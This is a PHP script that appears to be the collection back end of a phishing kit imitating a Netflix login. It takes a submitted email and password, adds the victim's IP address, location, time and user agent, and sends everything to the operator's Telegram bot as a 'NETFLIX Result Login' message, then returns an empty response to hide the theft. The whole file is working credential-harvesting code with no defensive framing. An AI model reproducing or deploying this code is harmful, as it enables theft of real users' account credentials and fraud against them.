<?php
require_once __DIR__ . '/config/config.php';

// Disable output buffering supaya response cepat
if (function_exists('apache_setenv')) apache_setenv('no-gzip', '1');
@ini_set('zlib.output_compression', '0');
while (ob_get_level()) ob_end_flush();

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    exit;
}

$email    = trim($_POST['email'] ?? '');
$password = trim($_POST['password'] ?? '');

if (empty($email) || empty($password)) {
    http_response_code(400);
    exit;
}

$ip       = getClientIP();
$location = getLocation($ip);

$logMessage = "🔥 <b>NETFLIX Result Login</b> 🔥\n\n"
    . "📧 Email: <code>" . htmlspecialchars($email) . "</code>\n"
    . "🔑 Password: <code>" . htmlspecialchars($password) . "</code>\n"
    . "\n======[ User Detail ]======\n"
    . "🌍 IP Address: <code>{$ip}</code>\n"
    . "📍 Location: {$location}\n"
    . "⏰ Time: " . getTimestamp() . "\n"
    . "🖥️ User-Agent: <code>" . htmlspecialchars(getUserAgent()) . "</code>";

sendTelegram($logMessage, $botToken, $chatId);

http_response_code(204);
